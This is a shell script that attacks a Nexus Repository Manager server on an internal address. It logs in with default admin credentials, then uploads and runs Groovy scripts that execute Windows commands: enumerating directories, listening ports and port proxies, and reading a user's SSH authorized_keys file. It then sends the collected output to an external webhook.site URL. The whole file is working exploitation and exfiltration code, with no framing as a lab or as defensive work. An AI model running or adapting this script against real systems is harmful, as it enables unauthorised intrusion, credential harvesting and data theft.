#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R14-START $(hostname) $(date)"
cat > /tmp/mk22003e.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w13", r'''netsh interface portproxy show all 2>&1''', "/tmp/nxw13.json")
mk("artex22003w14", r'''dir C:\nexus-3.9.0-01-win64 /b 2>&1 & dir C:\nexus-3.9.0-01-win64\sonatype-work /b 2>&1''', "/tmp/nxw14.json")
mk("artex22003w15", r'''dir C:\ssh /b 2>&1 & type C:\Users\Longse-Bale\.ssh\authorized_keys 2>&1 & dir C:\www /b 2>&1''', "/tmp/nxw15.json")
mk("artex22003w16", r'''dir C:\mobile-web-manage /b 2>&1 & netstat -ano | findstr LISTENING | findstr "127.0.0.1:22 127.0.0.1:2222 127.0.0.1:2306 127.0.0.1:8081 127.0.0.1:3306" 2>&1''', "/tmp/nxw16.json")
PYEOF
/usr/bin/python3 /tmp/mk22003e.py
for i in 13 14 15 16; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/ff$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 13 14 15 16; do
  echo "== WIN$i RUN =="
  curl -s -m 30 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/zz$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/zz$i; echo
done
} > /tmp/r14a.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r14a.txt "$HOOK/r14-win4" >/dev/null 2>&1
echo "R14-DONE"
echo "ARTEX22003-R14-END"
